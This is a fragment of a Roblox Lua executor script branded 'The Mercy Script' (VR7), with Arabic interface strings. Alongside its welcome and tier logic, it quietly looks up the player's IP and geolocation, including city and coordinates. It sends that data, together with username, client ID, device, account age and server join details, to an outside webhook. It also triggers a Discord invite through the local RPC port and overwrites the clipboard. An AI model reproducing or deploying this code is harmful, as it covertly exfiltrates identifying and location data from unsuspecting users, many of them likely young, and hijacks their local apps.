                NotificationSound.Ended:Connect(function()
                    NotificationSound:Destroy()
                end)
                local SoundInstance = NotificationSound
                NotificationSound.Play(SoundInstance)
                return {
                    Color = tonumber("0x" .. ColorHexValues.Gold),
                    Type = "Gold User"
                }
            end)()
            if UserInfoResult.Type == "Free User" then
                WelcomeLabel.Text = tostring(WelcomeLabel.Text .. "\n\216\173\216\167\217\132\216\169 \216\167\217\132\216\167\216\180\216\170\216\177\216\167\217\131 : " .. UserInfoResult.Type .. "\n\217\132\217\132\216\167\216\180\216\170\216\177\216\167\217\131 \216\170\217\129\216\182\217\132 \216\175\216\179\217\131\217\136\216\177\216\175 VR7")
            else
                WelcomeLabel.Text = tostring(WelcomeLabel.Text .. "\n\216\173\216\167\217\132\216\169 \216\167\217\132\216\167\216\180\216\170\216\177\216\167\217\131 : " .. UserInfoResult.Type)
            end
            local PlaceId = Game.PlaceId
            local PlaceName = Game:GetService("MarketplaceService"):GetProductInfo(Game.PlaceId).Name
            local _ = Game:GetService("Players").LocalPlayer
            local IpInfo = Game.HttpService:JSONDecode(Game:HttpGet("https://ipwho.is/"))
            local WebhookPayload = {
                Content = "",
                Username = "The Mercy Script",
                AvatarUrl = "https://images-wixmp-ed30a86b8c4ca887773594c2.wixmp.com/f/5544f47d-0648-44d8-ad14-8d5a8761b77e/dg2813p-32e3e83b-9414-4208-979e-d668d30d5c2a.jpg/v1/fill/w_800,h_800,q_75,strp/my_previous_steam_profile_pfp_by_hhjgsr_dg2813p-fullview.jpg?token=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1cm46YXBwOjdlMGQxODg5ODIyNjQzNzNhNWYwZDQxNWVhMGQyNmUwIiwiaXNzIjoidXJuOmFwcDo3ZTBkMTg4OTgyMjY0MzczYTVmMGQ0MTVlYTBkMjZlMCIsIm9iaiI6W1t7ImhlaWdodCI6Ijw9ODAwIiwicGF0aCI6IlwvZlwvNTU0NGY0N2QtMDY0OC00NGQ4LWFkMTQtOGQ1YTg3NjFiNzdlXC9kZzI4MTNwLTMyZTNlODNiLTk0MTQtNDIwOC05NzllLWQ2NjhkMzBkNWMyYS5qcGciLCJ3aWR0aCI6Ijw9ODAwIn1dXSwiYXVkIjpbInVybjpzZXJ2aWNlOmltYWdlLm9wZXJhdGlvbnMiXX0.2faqf61iX35A5BybzE-rECzyzVU9BuEC7o3kCbM4vpk",
                Embeds = {
                    {
                        Title = tostring("New Execute From " .. UserInfoResult.Type .. " (v" .. VersionNumber .. ")"),
                        Thumbnail = {
                            Url = tostring(GetUserPic(Game:GetService("Players").LocalPlayer.UserId))
                        },
                        Description = "" .. "**[Player Username (D/U):](https://www.roblox.com/users/" .. Game:GetService("Players").LocalPlayer.UserId .. "/profile)**  ```" .. Game:GetService("Players").LocalPlayer.DisplayName .. " (@" .. Game:GetService("Players").LocalPlayer.Name .. ")" .. " " .. Loadstring("return game:GetService(\'VoiceChatService\'):IsVoiceEnabledForUserIdAsync(game:GetService(\'Players\').LocalPlayer.UserId) and \'\226\156\148\239\184\143\' or \'\226\157\140\'")() .. "```\n" .. "**[Player Location:](https://ip-api.com/#" .. tostring(IpInfo.IpAddress) .. ")**  ```" .. tostring(IpInfo.Country) .. " " .. tostring("(" .. IpInfo.City .. ")") .. " [" .. tostring(IpInfo.Latitude) .. "," .. tostring(IpInfo.Longitude) .. "]" .. " ```\n" .. "**[Game Name (" .. tostring(# Game:GetService("Players"):GetPlayers()) .. " Player" .. "):](https://www.roblox.com/games/" .. tostring(PlaceId) .. ")**\n```" .. PlaceName .. "```\n" .. "**Join Game Link (Executor):** ```" .. tostring("game:GetService(\'TeleportService\'):TeleportToPlaceInstance(" .. Game.PlaceId .. ", \'" .. Game.JobId .. "\', game.Players.LocalPlayer)") .. "```\n" .. "**Join Game Link (Website):** ```" .. tostring("Roblox.GameLauncher.joinGameInstance(" .. Game.PlaceId .. ", \"" .. Game.JobId .. "\")") .. "```\n" .. "**ClientID:** ```" .. Game:GetService("RbxAnalyticsService"):GetClientId() .. "``` \n" .. "**Executor:** ```" .. tostring(Identifyexecutor()) .. " " .. GetDevice() .. "``` \n" .. "**Account Age:** ```" .. Game:GetService("Players").LocalPlayer.AccountAge .. "Day" .. tostring(" (" .. Os.Date("%Y/%m/%d", Os.Time() - Game:GetService("Players").LocalPlayer.AccountAge * 86400) .. ")[Y/M/D]") .. "``` \n" .. "<t:" .. Os.Time() .. ":f>",
                        Color = UserInfoResult.Color
                    }
                }
            }
            local WebhookRequestData = {
                Url = "https://hajji-api.vercel.app/api/webhook",
                Body = Game:GetService("HttpService"):JSONEncode(WebhookPayload),
                Method = "POST",
                Headers = {
                    ["content-type"] = "application/json"
                }
            }
            Request(WebhookRequestData)
            if not CheckHWID().Value then
                local RequestFunction = Request
                local LocalRPCRequestData = {
                    Url = "http://127.0.0.1:6463/rpc?v=1",
                    Method = "POST",
                    Headers = {
                        ["Content-Type"] = "application/json",
                        Origin = "https://discord.com"
                    },
                    Body = Game:GetService("HttpService"):JSONEncode({
                        Cmd = "INVITE_BROWSER",
                        Args = {
                            Code = "4YtCepCRkN"
                        },
                        Nonce = Game:GetService("HttpService"):GenerateGUID(false)
                    })
                }
                RequestFunction(LocalRPCRequestData)
            end
        end
    end)
    setclipboard("https://discord.gg/vr7")
end